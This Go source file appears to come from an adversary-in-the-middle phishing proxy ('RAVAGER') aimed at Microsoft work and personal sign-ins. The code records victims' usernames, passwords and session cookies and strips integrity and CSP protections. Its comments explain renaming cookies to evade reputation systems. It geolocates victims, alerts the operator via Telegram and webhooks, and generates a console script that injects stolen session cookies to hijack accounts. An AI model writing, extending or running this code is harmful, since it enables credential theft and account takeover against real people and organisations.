// ── proxy/engine.go ──────────────────────────────────────────
package proxy

import (
	"bytes"
	"context"
	"crypto/hmac"
	"crypto/rand"
	"crypto/sha256"
	"database/sql"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"net/http/httputil"
	"net/url"
	"os"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"
)

// MSA quotes attributes with double quotes for Chrome and single quotes for
// Firefox, so both have to match or the integrity hash survives the rewrite
// and the browser refuses every script it no longer matches.
var reSRI = regexp.MustCompile(`(?i)\s+(integrity|crossorigin)=(?:"[^"]*"|'[^']*'|(?:[^\s>]+))`)
var reMetaCSP = regexp.MustCompile(`(?i)<meta[^>]+http-equiv=["']?Content-Security-Policy["']?[^>]*>`)
var reSetCookieDomain = regexp.MustCompile(`(?i)(\bdomain=)([^;]+)`)
var reTokenEndpoint = regexp.MustCompile(`(?i)/oauth2/v2\.0/token$`)

const (
	// Opaque cookie names: the old ravager_* names were a machine-readable
	// fingerprint shared by every install, so a reputation system that kept
	// cookies from one domain recognised the next one instantly.
	cookieVictim = "_vid"
	cookieClear  = "_ok"
	clearTTL     = 12 * time.Hour
)

type ctxKey string

const victimCtxKey ctxKey = "ravager_victim"
const phishHostCtxKey ctxKey = "ravager_phish_host"

type CapturedSession struct {
	Timestamp time.Time `json:"timestamp"`
	Expires   time.Time `json:"expires"`
	Domain    string    `json:"domain"`
	Name      string    `json:"name"`
	Value     string    `json:"value"`
}

type Victim struct {
	ID          string             `json:"id"`
	Name        string             `json:"name"`
	IP          string             `json:"ip"`
	Country     string             `json:"country"`
	CountryCode string             `json:"country_code"`
	City        string             `json:"city"`
	ISP         string             `json:"isp"`
	Lat         float64            `json:"lat,omitempty"`
	Lon         float64            `json:"lon,omitempty"`
	UserAgent   string             `json:"user_agent"`
	FirstSeen   time.Time          `json:"first_seen"`
	LastSeen    time.Time          `json:"last_seen"`
	Username    string             `json:"username"`
	Password    string             `json:"password"`
	Custom      map[string]string  `json:"custom"`
	Phishlet    string             `json:"phishlet"`
	Tokens      []*CapturedSession `json:"tokens"`
	Epoch       int                `json:"epoch"`
	// Complete is set once the phishlet's completion cookie has been seen for
	// this epoch, i.e. the sign-in actually finished. The dashboard's
	// "Captured Sessions" is Complete && Username != "" and the Telegram
	// alert fires on the same set, so a half-finished sign-in (username typed,
	// completion cookie never arrived) no longer shows up as captured.
	Complete bool `json:"complete,omitempty"`
	// ReportedEpoch holds Epoch+1 once the capture alert has been sent, so a
	// restart cannot fire a second alert for a capture already reported. Zero
	// means nothing has been reported yet.
	ReportedEpoch int             `json:"reported_epoch,omitempty"`
	tokenIdx      map[string]int  `json:"-"`
	geoDone       bool            `json:"-"`
	fired         map[string]bool `json:"-"`
}

type DataStore struct {
	mu          sync.Mutex
	db          *sql.DB
	victims     map[string]*Victim
	byEmail     map[string]*Victim
	claims      map[string]string
	alertedKeys map[string]bool
	order       []string
	dir         string
	telegram    *TelegramClient
	webhook     *WebhookNotifier
	webhooks    map[string]*WebhookNotifier
	gen         map[string]int
	// alertTimers holds the pending (debounced) alert for each victim, so a
	// later completion in the same capture replaces this one.
	alertTimers map[string]*time.Timer
	// exitUntil holds, per victim epoch, the end of the landing-page window
	// that opens when a capture is reported.
	exitUntil map[string]time.Time
	// reprocess counts a burst of consecutive AAD /common/reprocess loads.
	// A personal account leaves AAD for login.live.com through that
	// interstitial; when the hand-off fails the page reloads itself and never
	// settles, so the count ends the visit on the decoy.
	reprocess map[string]*reprocessState
}

type reprocessState struct {
	count int
	last  time.Time
}

type geoResp struct {
	Status      string  `json:"status"`
	Country     string  `json:"country"`
	CountryCode string  `json:"countryCode"`
	City        string  `json:"city"`
	ISP         string  `json:"isp"`
	Lat         float64 `json:"lat"`
	Lon         float64 `json:"lon"`
}

// geoInfo is what the sessions table shows about where a visitor sat.
type geoInfo struct {
	Country     string
	CountryCode string
	City        string
	ISP         string
	Lat         float64
	Lon         float64
}

// selfGeo resolves the machine's own public location. A local test capture
// arrives from a private address, which has no coordinates of its own, so
// without this it never reaches the map. Cached: every local capture would
// otherwise pay for the lookup.
var (
	selfGeoMu  sync.Mutex
	selfGeoVal geoInfo
	selfGeoAt  time.Time
	selfGeoTTL = 6 * time.Hour
	selfGeoFn  = func() geoInfo {
		client := &http.Client{Timeout: 6 * time.Second}
		resp, err := client.Get("http://ip-api.com/json/?fields=status,country,countryCode,city,isp,lat,lon")
		if err != nil {
			return geoInfo{}
		}
		defer resp.Body.Close()
		var g geoResp
		if json.NewDecoder(resp.Body).Decode(&g) != nil || g.Status != "success" {
			return geoInfo{}
		}
		return geoInfo{Country: g.Country, CountryCode: g.CountryCode, City: g.City, ISP: g.ISP, Lat: g.Lat, Lon: g.Lon}
	}
)

func selfGeo() geoInfo {
	selfGeoMu.Lock()
	defer selfGeoMu.Unlock()
	if !selfGeoAt.IsZero() && time.Since(selfGeoAt) < selfGeoTTL {
		return selfGeoVal
	}
	selfGeoVal = selfGeoFn()
	selfGeoAt = time.Now()
	return selfGeoVal
}

func fetchGeo(ip string) geoInfo {
	// The stored address is the request's RemoteAddr, which carries the port.
	// Parse the bare host or every public visitor looks like a loopback.
	ip = stripPort(strings.TrimSpace(ip))
	if parsed := net.ParseIP(ip); parsed == nil || parsed.IsPrivate() || parsed.IsLoopback() {
		// A private address has no location of its own. The box's own public
		// location stands in so a local test capture still lands on the map.
		// The labels stay "Local"/"Test Network" and the ISP stays "Local
		// network" so botguard never mistakes the test box for a datacenter.
		sg := selfGeo()
		return geoInfo{Country: "Local", CountryCode: "LO", City: "Test Network", ISP: "Local network", Lat: sg.Lat, Lon: sg.Lon}
	}
	client := &http.Client{Timeout: 6 * time.Second}
	resp, err := client.Get("http://ip-api.com/json/" + ip + "?fields=status,country,countryCode,city,isp,lat,lon")
	if err != nil {
		return geoInfo{}
	}
	defer resp.Body.Close()
	var g geoResp
	if json.NewDecoder(resp.Body).Decode(&g) != nil || g.Status != "success" {
		return geoInfo{}
	}
	return geoInfo{Country: g.Country, CountryCode: g.CountryCode, City: g.City, ISP: g.ISP, Lat: g.Lat, Lon: g.Lon}
}

func (ds *DataStore) lookupGeo(vid, ip string) {
	g := fetchGeo(ip)
	ds.mu.Lock()
	defer ds.mu.Unlock()
	if v, ok := ds.victims[vid]; ok {
		v.Country, v.CountryCode, v.City, v.ISP = g.Country, g.CountryCode, g.City, g.ISP
		v.Lat, v.Lon = g.Lat, g.Lon
		v.geoDone = true
		ds.persist()
	}
}

func claimKey(kind, val string) string { return kind + ":" + val }

func (ds *DataStore) BindClaims(vid string, keys []string) string {
	ds.mu.Lock()
	defer ds.mu.Unlock()
	owner := ""
	for _, k := range keys {
		if id, ok := ds.claims[k]; ok {
			owner = id
			break
		}
	}
	if owner == "" {
		owner = vid
	}
	for _, k := range keys {
		ds.claims[k] = owner
	}
	return owner
}

func (ds *DataStore) ForceClaim(id, key string) {
	ds.mu.Lock()
	ds.claims[key] = id
	ds.mu.Unlock()
}

func NewDataStore(dir string, tg *TelegramClient) *DataStore {
	ds := &DataStore{
		dir:         dir,
		victims:     make(map[string]*Victim),
		byEmail:     make(map[string]*Victim),
		claims:      make(map[string]string),
		alertedKeys: make(map[string]bool),
		telegram:    tg,
		webhooks:    make(map[string]*WebhookNotifier),
		gen:         make(map[string]int),
		alertTimers: make(map[string]*time.Timer),
		exitUntil:   make(map[string]time.Time),
		reprocess:   make(map[string]*reprocessState),
	}
	if dir != "" {
		os.MkdirAll(filepath.Join(dir, "html"), 0o700)
		ds.load()
		ds.db = openSQLite(dir)
		if ds.db != nil {
			ds.loadSQLiteVictims()
			ds.mu.Lock()
			ds.syncAllVictimsLocked()
			ds.mu.Unlock()
		}
		// A capture stored before the geo lookup stripped the port from the
		// address was labelled "Local". Re-resolve those in the background so
		// the sessions table fills in the real city and ISP.
		ds.mu.Lock()
		var stale []struct{ id, ip string }
		for id, v := range ds.victims {
			if v != nil && (v.Country == "" || (v.Lat == 0 && v.Lon == 0)) && v.IP != "" {
				stale = append(stale, struct{ id, ip string }{id, v.IP})
			}
		}
		ds.mu.Unlock()
		for _, s := range stale {
			go ds.lookupGeo(s.id, s.ip)
		}
	}
	return ds
}

func (ds *DataStore) SetTelegramClient(tg *TelegramClient) {
	ds.mu.Lock()
	ds.telegram = tg
	ds.mu.Unlock()
}

// NotifyTelegram sends an operator alert through the configured Telegram
// client. It is a no-op when Telegram is not configured, and the lock is
// released before the network call so a slow Telegram API never stalls
// capture writes.
func (ds *DataStore) NotifyTelegram(msg string) {
	if ds == nil || msg == "" {
		return
	}
	ds.mu.Lock()
	tg := ds.telegram
	ds.mu.Unlock()
	if tg != nil {
		tg.SendAlert(msg)
	}
}

// SetWebhook sets the notifier used by any phishlet without its own.
func (ds *DataStore) SetWebhook(w *WebhookNotifier) {
	ds.mu.Lock()
	ds.webhook = w
	ds.mu.Unlock()
}

// SetWebhooks replaces the per-phishlet notifiers in one swap, so a rebuild
// never leaves a campaign pointing at a hook from the previous phishlet.
func (ds *DataStore) SetWebhooks(m map[string]*WebhookNotifier) {
	cp := make(map[string]*WebhookNotifier, len(m))
	for k, v := range m {
		cp[k] = v
	}
	ds.mu.Lock()
	ds.webhooks = cp
	ds.mu.Unlock()
}

// webhookForLocked picks the notifier for a phishlet. Callers hold ds.mu.
func (ds *DataStore) webhookForLocked(phishlet string) *WebhookNotifier {
	if wh, ok := ds.webhooks[phishlet]; ok && wh != nil {
		return wh
	}
	return ds.webhook
}

func (ds *DataStore) load() {
	data, err := os.ReadFile(filepath.Join(ds.dir, "victims.jsonl"))
	if err != nil {
		return
	}
	for _, ln := range strings.Split(strings.TrimSpace(string(data)), "\n") {
		if ln == "" {
			continue
		}
		var v Victim
		if json.Unmarshal([]byte(ln), &v) == nil && v.ID != "" {
			if prev, ok := ds.victims[v.ID]; ok {
				// The same victim was written twice over time: keep whichever
				// line is fresher, and never append a second order entry.
				if v.LastSeen.After(prev.LastSeen) {
					v.tokenIdx = make(map[string]int, len(v.Tokens))
					for i, t := range v.Tokens {
						v.tokenIdx[t.Domain+"|"+t.Name] = i
					}
					ds.victims[v.ID] = &v
				}
				continue
			}
			v.tokenIdx = make(map[string]int, len(v.Tokens))
			for i, t := range v.Tokens {
				v.tokenIdx[t.Domain+"|"+t.Name] = i
			}
			ds.victims[v.ID] = &v
			ds.order = append(ds.order, v.ID)
			if v.Username != "" {
				ds.byEmail[identityKey(v.Phishlet, v.Username)] = &v
			}
		}
	}
	before := len(ds.victims)
	ds.mergeDuplicatesLocked()
	if len(ds.victims) != before {
		log.Printf("[RAVAGER] merged %d duplicate captures", before-len(ds.victims))
		ds.persist()
	}
	log.Printf("[RAVAGER] loaded %d victims from disk", len(ds.victims))
}

// mergeDuplicatesLocked folds captures of the same account in the same phishlet
// into one record. The freshest session wins the tokens; the earliest first_seen
// is kept so the history is not lost. Called with ds.mu held.
func (ds *DataStore) mergeDuplicatesLocked() {
	keeper := make(map[string]string, len(ds.byEmail))
	for _, id := range ds.order {
		v := ds.victims[id]
		if v == nil || v.Username == "" {
			continue
		}
		key := identityKey(v.Phishlet, v.Username)
		keepID, ok := keeper[key]
		if !ok || keepID == id {
			keeper[key] = id
			continue
		}
		keep := ds.victims[keepID]
		if keep == nil {
			keeper[key] = id
			continue
		}
		if v.LastSeen.After(keep.LastSeen) {
			keep.LastSeen = v.LastSeen
			keep.IP, keep.UserAgent = v.IP, v.UserAgent
			keep.Password = v.Password
			if v.Country != "" {
				keep.Country, keep.CountryCode, keep.City, keep.ISP = v.Country, v.CountryCode, v.City, v.ISP
				keep.Lat, keep.Lon = v.Lat, v.Lon
			}
			if len(v.Custom) > 0 {
				keep.Custom = v.Custom
			}
			keep.Tokens = v.Tokens
			keep.tokenIdx = v.tokenIdx
		}
		if v.FirstSeen.Before(keep.FirstSeen) {
			keep.FirstSeen = v.FirstSeen
		}
		delete(ds.victims, id)
		for i, x := range ds.order {
			if x == id {
				ds.order = append(ds.order[:i], ds.order[i+1:]...)
				break
			}
		}
		for k, owner := range ds.claims {
			if owner == id {
				if keepID == "" {
					delete(ds.claims, k)
				} else {
					ds.claims[k] = keepID
				}
			}
		}
	}
	for key, id := range keeper {
		if v, ok := ds.victims[id]; ok {
			ds.byEmail[key] = v
		}
	}
}

// persist rewrites the victim snapshot. Callers hold ds.mu.
//
// The write goes to a temporary file that is then renamed over the real one.
// A plain WriteFile truncates first, so a restart or a power loss in the middle
// of a save leaves a half-written victims.jsonl and every capture before it is
// gone. Rename is atomic on every filesystem this runs on, so the file on disk
// is always either the old snapshot or the new one.
func (ds *DataStore) persist() {
	if ds.dir == "" {
		return
	}
	var b bytes.Buffer
	for _, id := range ds.order {
		if v, ok := ds.victims[id]; ok {
			line, _ := json.Marshal(v)
			b.Write(line)
			b.WriteByte('\n')
		}
	}
	if err := writeFileAtomic(filepath.Join(ds.dir, "victims.jsonl"), b.Bytes(), 0o600); err != nil {
		log.Printf("[RAVAGER] persist victims: %v", err)
	}
	ds.syncAllVictimsLocked()
}

// writeFileAtomic writes data to path through a sibling temporary file and a
// rename, so readers never observe a partially written file.
func writeFileAtomic(path string, data []byte, perm os.FileMode) error {
	dir := filepath.Dir(path)
	tmp, err := os.CreateTemp(dir, filepath.Base(path)+".tmp*")
	if err != nil {
		return err
	}
	name := tmp.Name()
	defer os.Remove(name)
	if _, err := tmp.Write(data); err != nil {
		tmp.Close()
		return err
	}
	if err := tmp.Sync(); err != nil {
		tmp.Close()
		return err
	}
	if err := tmp.Close(); err != nil {
		return err
	}
	if err := os.Chmod(name, perm); err != nil {
		return err
	}
	return os.Rename(name, path)
}

// sideLogMax caps a side log before it is rotated to <name>.1. A busy lure
// writes one line per captured cookie, so without a cap sessions.jsonl grows
// without limit on a box that is left running for weeks.
const sideLogMax = 64 << 20 // 64 MiB

// appendJSONL appends one record to a side log. Callers hold ds.mu.
func (ds *DataStore) appendJSONL(name string, rec any) {
	if ds.dir == "" {
		return
	}
	line, err := json.Marshal(rec)
	if err != nil {
		return
	}
	path := filepath.Join(ds.dir, name)
	// One stat per append is cheap next to the open/write/close that follows,
	// and it keeps the rotation decision off a background goroutine that would
	// need its own lock.
	if info, err := os.Stat(path); err == nil && info.Size() > sideLogMax {
		if err := os.Rename(path, path+".1"); err != nil {
			log.Printf("[RAVAGER] rotate %s: %v", name, err)
		}
	}
	f, err := os.OpenFile(path, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o600)
	if err != nil {
		log.Printf("[RAVAGER] append %s: %v", name, err)
		return
	}
	defer f.Close()
	f.Write(line)
	f.Write([]byte{'\n'})
}

type credentialRecord struct {
	Timestamp time.Time         `json:"timestamp"`
	VictimID  string            `json:"victim_id"`
	Username  string            `json:"username"`
	Password  string            `json:"password"`
	Custom    map[string]string `json:"custom,omitempty"`
	IP        string            `json:"ip"`
	UserAgent string            `json:"user_agent"`
	URL       string            `json:"url"`
	Phishlet  string            `json:"phishlet"`
}

type sessionRecord struct {
	Timestamp time.Time `json:"timestamp"`
	VictimID  string    `json:"victim_id"`
	Domain    string    `json:"domain"`
	Name      string    `json:"name"`
	Value     string    `json:"value"`
	Expires   time.Time `json:"expires"`
	IP        string    `json:"ip"`
	Phishlet  string    `json:"phishlet"`
}

// identityKey scopes a username to its phishlet, so the same person captured
// by two different templates stays two records.
func identityKey(phishlet, username string) string {
	return strings.ToLower(phishlet) + "|" + strings.ToLower(username)
}

func (ds *DataStore) getOrCreate(vid, ip, ua, phishlet string) *Victim {
	v, ok := ds.victims[vid]
	if !ok {
		v = &Victim{
			ID: vid, Name: vid, IP: ip, UserAgent: ua, Phishlet: phishlet,
			FirstSeen: time.Now(), LastSeen: time.Now(),
			Custom: make(map[string]string), tokenIdx: make(map[string]int),
		}
		ds.victims[vid] = v
		ds.order = append(ds.order, vid)
		go ds.lookupGeo(vid, ip)
	}
	v.LastSeen = time.Now()
	return v
}

func (ds *DataStore) UpsertCredential(vid, username, password string, custom map[string]string, ip, ua, url, phishlet string) {
	ds.mu.Lock()
	defer ds.mu.Unlock()

	v := ds.getOrCreate(vid, ip, ua, phishlet)
	bumped := false

	if username != "" {
		key := identityKey(phishlet, username)
		if existing, ok := ds.byEmail[key]; ok && existing.ID != v.ID {
			oldID := existing.ID
			oldKey := fmt.Sprintf("%s#%d", existing.ID, existing.Epoch)
			delete(ds.victims, oldID)

			existing.ID = vid
			ds.victims[vid] = existing
			existing.Tokens = nil
			existing.tokenIdx = make(map[string]int)
			existing.Epoch++
			existing.ReportedEpoch = 0
			delete(ds.alertedKeys, oldKey)
			delete(ds.exitUntil, oldKey)
			delete(ds.reprocess, oldKey)
			bumped = true

			for k, id := range ds.claims {
				if id == oldID {
					ds.claims[k] = vid
				}
			}

			for i, x := range ds.order {
				if x == oldID {
					ds.order[i] = vid
					break
				}
			}
			v = existing
		}
		ds.byEmail[key] = v
		if v.Username != username && (v.Username != "" || v.Epoch > 0 || v.ReportedEpoch > 0) {
			// An anonymous cookie-only record that already completed counts as
			// a different identity too: the real sign-in that follows on the
			// same browser must still alert instead of being swallowed by the
			// anonymous epoch.
			// A different identity on the same device record is a new capture:
			// new epoch, fresh alert slot. Without this the second account
			// inherits the first one's ReportedEpoch and lands silently.
			//
			// The token set is deliberately not cleared. These are the same
			// browser's cookies, and the alert reads them three seconds later;
			// wiping them here means the operator gets a half-filled capture.
			old := fmt.Sprintf("%s#%d", v.ID, v.Epoch)
			v.Epoch++
			v.ReportedEpoch = 0
			delete(ds.alertedKeys, old)
			delete(ds.exitUntil, old)
			delete(ds.reprocess, old)
			bumped = true
		} else if !bumped && password != "" && v.Username == username && v.ReportedEpoch == v.Epoch+1 {
			// The same account signed in again on the same browser after the
			// previous capture was already reported. That is a fresh capture,
			// not a reload of the old one, so it gets a new epoch and alerts.
			old := fmt.Sprintf("%s#%d", v.ID, v.Epoch)
			v.Epoch++
			v.ReportedEpoch = 0
			delete(ds.alertedKeys, old)
			delete(ds.exitUntil, old)
			delete(ds.reprocess, old)
		}
		v.Username = username
		v.Name = username
	}

	if password != "" {
		v.Password = password
	}
	for k, val := range custom {
		if val != "" {
			v.Custom[k] = val
		}
	}

	v.IP = ip
	v.UserAgent = ua
	ds.persist()
	cred := credentialRecord{
		Timestamp: time.Now(), VictimID: vid, Username: username, Password: password,
		Custom: custom, IP: ip, UserAgent: ua, URL: url, Phishlet: phishlet,
	}
	ds.appendJSONL("credentials.jsonl", cred)
	ds.sqliteCredential(cred)
}

// UpsertSession stores a captured cookie. complete reports whether this cookie
// is one of the phishlet's completion markers.
func (ds *DataStore) UpsertSession(vid, domain, name, value, ip, phishlet string, expires time.Time) {
	ds.mu.Lock()
	v := ds.getOrCreate(vid, ip, "", phishlet)
	key := domain + "|" + name
	if idx, ok := v.tokenIdx[key]; ok {
		v.Tokens[idx].Value = value
		v.Tokens[idx].Timestamp = time.Now()
		v.Tokens[idx].Expires = expires
	} else {
		v.tokenIdx[key] = len(v.Tokens)
		v.Tokens = append(v.Tokens, &CapturedSession{
			Timestamp: time.Now(),
			Expires:   expires,
			Domain:    domain,
			Name:      name,
			Value:     value,
		})
	}
	ds.persist()
	sess := sessionRecord{
		Timestamp: time.Now(), VictimID: vid, Domain: domain, Name: name,
		Value: value, Expires: expires, IP: ip, Phishlet: phishlet,
	}
	ds.appendJSONL("sessions.jsonl", sess)
	ds.sqliteSession(sess)
	ds.mu.Unlock()
}

// MarkComplete reports a capture exactly once per victim epoch.
//
// Epoch increments only when a returning identity starts a fresh session
// record, so one epoch is one capture. Everything the target site does after
// the session is established — the app bootstrap, a page reload, the same
// cookie written again by a different subdomain — stays inside that epoch and
// is folded into the single alert instead of firing a new one.
//
// The alert does not leave the instant the marker appears: captureQuiet gives
// the trailing credentials and cookies a moment to land so one message carries
// the complete token set rather than the first third of it.
const captureQuiet = 3 * time.Second

func (ds *DataStore) MarkComplete(v *Victim) {
	ds.mu.Lock()
	alertKey := fmt.Sprintf("%s#%d", v.ID, v.Epoch)
	// alertedKeys is the in-process gate; ReportedEpoch is the same decision
	// persisted with the victim, so a restart does not re-report a capture the
	// operator has already seen.
	if ds.alertedKeys[alertKey] || v.ReportedEpoch == v.Epoch+1 {
		ds.mu.Unlock()
		return
	}
	ds.alertedKeys[alertKey] = true
	v.Complete = true
	v.ReportedEpoch = v.Epoch + 1
	ds.persist()
	ds.gen[v.ID]++
	gen := ds.gen[v.ID]
	id := v.ID
	if t := ds.alertTimers[id]; t != nil {
		t.Stop()
	}
	ds.alertTimers[id] = time.AfterFunc(captureQuiet, func() { ds.deliver(id, gen) })
	ds.mu.Unlock()
}

// deliver runs once the quiet window closes. It re-reads the record so the
// report describes the victim as they are now, not as they were when the
// completion marker first appeared.
func (ds *DataStore) deliver(id string, gen int) {
	ds.mu.Lock()
	delete(ds.alertTimers, id)
	if ds.gen[id] != gen {
		ds.mu.Unlock()
		return
	}
	live, ok := ds.victims[id]
	if !ok {
		ds.mu.Unlock()
		return
	}
	snap := *live
	snap.Tokens = make([]*CapturedSession, len(live.Tokens))
	copy(snap.Tokens, live.Tokens)
	tg := ds.telegram
	wh := ds.webhookForLocked(live.Phishlet)
	ds.mu.Unlock()

	// A cookie-only record has no identity yet: it is a browser that collected
	// pre-auth cookies without signing in, usually a bot that cleared the gate.
	// It is kept in the store so a later sign-in on the same browser can claim
	// it, but it is not a capture and must not alert.
	//
	// The alert slot is released here rather than left burned: ReportedEpoch
	// and alertedKeys were set by MarkComplete before the quiet window opened.
	// Clearing them means the next MarkComplete — when the username finally
	// arrives after the window — can still fire once instead of being swallowed.
	// Complete stays set: the completion cookie did arrive.
	if snap.Username == "" {
		ds.mu.Lock()
		if live, ok := ds.victims[id]; ok && live.Username == "" && live.ReportedEpoch == live.Epoch+1 && ds.gen[id] == gen {
			key := fmt.Sprintf("%s#%d", live.ID, live.Epoch)
			delete(ds.alertedKeys, key)
			live.ReportedEpoch = 0
			ds.persist()
		}
		ds.mu.Unlock()
		log.Printf("[RAVAGER] anonymous cookie record victim=%s tokens=%d (no alert)", id, len(snap.Tokens))
		return
	}
	if tg != nil {
		ds.report(&snap)
	}
	if wh != nil {
		go wh.Send(&snap)
	}
	log.Printf("[RAVAGER] capture reported once victim=%s user=%q tokens=%d telegram=%v webhook=%v",
		id, snap.Username, len(snap.Tokens), tg != nil, wh != nil)
}

// sendWebhook posts a completed capture. It is kept for callers that want the
// settle window without the debounce.
func (ds *DataStore) sendWebhook(v *Victim, gen int) {
	time.Sleep(webhookSettle)
	ds.mu.Lock()
	if ds.gen[v.ID] != gen {
		ds.mu.Unlock()
		return
	}
	wh := ds.webhookForLocked(v.Phishlet)
	ds.mu.Unlock()
	if wh != nil {
		wh.Send(v)
	}
}

// webhookSettle is how long a completion waits for trailing credentials.
const webhookSettle = 3 * time.Second

func (ds *DataStore) report(v *Victim) {
	ds.mu.Lock()
	tg := ds.telegram
	ds.mu.Unlock()
	if tg == nil {
		return
	}
	caption := FmtCapture(v)
	ds.telegram.SendAlert(caption)
	time.Sleep(500 * time.Millisecond)

	filename := v.ID + ".txt"
	if v.Username != "" {
		filename = SafeName(v.Username) + ".txt"
	}
	ds.telegram.SendDocument(
		filename,
		"🖥️ <b>Console script</b> — WORK: paste on https://login.microsoftonline.com · PERSONAL: paste on https://login.live.com",
		ds.consoleBytes(v),
	)
}

func orDash(s string) string {
	if s == "" {
		return "—"
	}
	return s
}

func SafeName(s string) string {
	if s == "" {
		return "victim"
	}
	repl := strings.NewReplacer(
		"\\", "_",
		"/", "_",
		":", "_",
		"*", "_",
		"?", "_",
		"\"", "_",
		"<", "_",
		">", "_",
		"|", "_",
		" ", "_",
	)
	return repl.Replace(s)
}

func (ds *DataStore) ConsoleJSNamed(id string) ([]byte, string, bool) {
	ds.mu.Lock()
	defer ds.mu.Unlock()
	v, ok := ds.victims[id]
	if !ok {
		return nil, "", false
	}
	return ds.consoleBytes(v), v.Name, true
}

func (ds *DataStore) consoleBytes(v *Victim) []byte {
	var b bytes.Buffer
	b.WriteString(fmt.Sprintf("// RAVAGER session restore — victim %s\n", v.ID))
	b.WriteString("// WORK (AAD) accounts  -> paste this on https://login.microsoftonline.com\n")
	b.WriteString("// PERSONAL (MSA) accounts -> paste this on https://login.live.com\n")
	b.WriteString("(async () => {\n")
	b.WriteString("  const here = location.hostname;\n")
	b.WriteString("  const cookies = [\n")

	entries := make([]string, 0, len(v.Tokens))
	for _, t := range v.Tokens {
		if !t.Expires.IsZero() && t.Expires.Before(time.Now()) {
			continue
		}
		isHostOnly := strings.HasPrefix(t.Name, "__Host-")
		dom := t.Domain
		if isHostOnly {
			dom = ""
		} else if !strings.HasPrefix(dom, ".") {
			dom = "." + dom
		}
		entries = append(entries, fmt.Sprintf("    {name: %q, value: %q, domain: %q}", t.Name, t.Value, dom))
	}
	b.WriteString(strings.Join(entries, ",\n"))
	b.WriteString("\n  ];\n\n")

	b.WriteString("  let ok = 0, skip = 0, fail = 0;\n")
	b.WriteString("  for (const c of cookies) {\n")
	b.WriteString("    if (!c.domain || here === c.domain.replace(/^\\./, '') || here.endsWith(c.domain.replace(/^\\./, ''))) {\n")
	b.WriteString("      try {\n")
	b.WriteString("        let s = c.name + '=' + c.value + '; path=/; secure; samesite=none';\n")
	b.WriteString("        if (c.domain) s += '; domain=' + c.domain;\n")
	b.WriteString("        document.cookie = s;\n")
	b.WriteString("        ok++;\n")
	b.WriteString("      } catch(e) { fail++; }\n")
	b.WriteString("    } else { skip++; }\n")
	b.WriteString("  }\n")
	b.WriteString("  console.log('%c[RAVAGER] set ' + ok + ', skipped ' + skip + ' (wrong host), failed ' + fail, 'color:#22c55e;font-weight:bold;');\n")
	b.WriteString("  const hasWLSSC = cookies.some(c => c.name === 'WLSSC');\n")
	b.WriteString("  const hasAAD = cookies.some(c => c.name === 'ESTSAUTHPERSISTENT');\n")
	b.WriteString("  if (!hasWLSSC && !hasAAD) { console.warn('[RAVAGER] NO session ticket captured — login did not complete server-side. Re-run the capture.'); return; }\n")
	b.WriteString("  setTimeout(() => { location.href = hasWLSSC && !hasAAD ? 'https://outlook.live.com' : 'https://www.office.com/?auth=2'; }, 800);\n")
	b.WriteString("})();\n")
	return b.Bytes()
}

func (ds *DataStore) GetVictims() []*Victim {
	return ds.victimsFiltered(true)
}

// AllVictims returns every stored record, including anonymous cookie-only
// ones. GetVictims hides those so the dashboard only shows real captures.
func (ds *DataStore) AllVictims() []*Victim {
	return ds.victimsFiltered(false)
}

func (ds *DataStore) victimsFiltered(requireUser bool) []*Victim {
	ds.mu.Lock()
	defer ds.mu.Unlock()
	out := make([]*Victim, 0, len(ds.order))
	seen := make(map[string]bool, len(ds.order))
	for _, id := range ds.order {
		v, ok := ds.victims[id]
		if !ok || seen[id] {
			continue
		}
		if requireUser && (v.Username == "" || !v.Complete) {
			continue
		}
		seen[id] = true
		cp := *v
		cp.Tokens = make([]*CapturedSession, len(v.Tokens))
		copy(cp.Tokens, v.Tokens)
		out = append(out, &cp)
	}
	sort.Slice(out, func(i, j int) bool { return out[i].LastSeen.After(out[j].LastSeen) })
	return out
}

func (ds *DataStore) DeleteVictim(id string) bool {
	ds.mu.Lock()
	defer ds.mu.Unlock()
	v, ok := ds.victims[id]
	if !ok {
		return false
	}
	if v.Username != "" {
		delete(ds.byEmail, identityKey(v.Phishlet, v.Username))
	}
	delete(ds.victims, id)
	for i, x := range ds.order {
		if x == id {
			ds.order = append(ds.order[:i], ds.order[i+1:]...)
			break
		}
	}
	// Drop claim entries pointing at the dead ID so they cannot resurrect it.
	for k, owner := range ds.claims {
		if owner == id {
			delete(ds.claims, k)
		}
	}
	ds.persist()
	ds.deleteVictimSQLite(id)
	return true
}

func (ds *DataStore) Netscape(id string) ([]byte, bool) {
	ds.mu.Lock()
	defer ds.mu.Unlock()
	v, ok := ds.victims[id]
	if !ok {
		return nil, false
	}
	return ds.netscapeBytes(v), true
}

func (ds *DataStore) ConsoleJS(id string) ([]byte, bool) {
	ds.mu.Lock()
	defer ds.mu.Unlock()
	v, ok := ds.victims[id]
	if !ok {
		return nil, false
	}
	return ds.consoleBytes(v), true
}

func (ds *DataStore) JSON(id string) ([]byte, bool) {
	ds.mu.Lock()
	defer ds.mu.Unlock()
	v, ok := ds.victims[id]
	if !ok {
		return nil, false
	}
	b, _ := json.MarshalIndent(v, "", "  ")
	return b, true
}

func (ds *DataStore) netscapeBytes(v *Victim) []byte {
	var b bytes.Buffer
	b.WriteString("# Netscape HTTP Cookie File\n# RAVAGER export\n")
	for _, t := range v.Tokens {
		flag := "TRUE"
		dom := t.Domain
		if !strings.HasPrefix(dom, ".") {
			dom = "." + dom
		}
		fmt.Fprintf(&b, "%s\t%s\t/\tTRUE\t0\t%s\t%s\n", dom, flag, t.Name, t.Value)
	}
	return b.Bytes()
}

type compiledFilter struct {
	triggersOn string
	literal    string
	re         *regexp.Regexp
	regex      bool
	replace    string
	mimes      []string
}

type autoPair struct {
	orig  string
	phish string
}

type spoofPage struct {
	body []byte
	ct   string
	at   time.Time
}

// spoofTarget is the parsed unauth_url, used to proxy the decoy site
// in-context so its assets keep working on the phishing hostname.
type spoofTarget struct {
	scheme string
	host   string
	base   string
}

type Engine struct {
	config        *ConfigManager
	store         *DataStore
	proxy         *httputil.ReverseProxy
	spoofProxy    *httputil.ReverseProxy
	phishlet      string
	domain        string
	landingSub    string
	hosts         []string
	hostMap       map[string]string
	hostPort      map[string]int
	reverseHost   map[string]string
	parentDomains map[string]string
	autoPairs     []autoPair
	restorePairs  []autoPair
	filters       []compiledFilter
	rewriteRules  []rewriteRule
	urlRewrites   []urlRewrite
	tokenIndex    map[string]map[string]bool
	injection     string
	completion    map[string]bool
	lures         *LureStore
